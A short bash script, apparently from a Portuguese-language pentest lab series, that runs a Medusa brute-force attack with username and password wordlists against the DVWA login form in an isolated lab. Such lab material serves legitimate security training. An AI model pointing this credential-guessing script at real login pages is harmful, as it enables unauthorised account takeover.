#!/bin/bash
# =============================================================================
# 02_dvwa_bruteforce.sh
# Ataque de força bruta ao formulário de login do DVWA (nível "low") usando
# o módulo web-form do Medusa.
# Uso: ./02_dvwa_bruteforce.sh <IP_DO_ALVO> <PHPSESSID> <security_cookie>
# Ambiente: laboratório isolado (rede host-only)
# =============================================================================

set -euo pipefail

ALVO="${1:-192.168.56.102}"
PHPSESSID="${2:-COLOQUE_AQUI_O_SESSIONID}"
SECURITY="${3:-low}"
USUARIOS="../wordlists/usuarios.txt"
SENHAS="../wordlists/senhas.txt"

echo "[*] Pré-requisito: faça login uma vez no DVWA pelo navegador,"
echo "    capture o cookie PHPSESSID (F12 > Application/Storage > Cookies)"
echo "    e ajuste o nível de segurança do DVWA para 'low' em DVWA Security."
echo

echo "[*] Iniciando ataque de força bruta no formulário web do DVWA"
medusa -h "$ALVO" \
       -U "$USUARIOS" \
       -P "$SENHAS" \
       -M http \
       -m DIR:/dvwa/vulnerabilities/brute/ \
       -m FORM:"username=^USER^&password=^PASS^&Login=Login" \
       -m COOKIE:"PHPSESSID=${PHPSESSID}; security=${SECURITY}" \
       -m DENY_SIGNAL:"Username and/or password incorrect" \
       -t 4 \
       -O resultado_dvwa.log

echo "[*] Resultado salvo em resultado_dvwa.log"
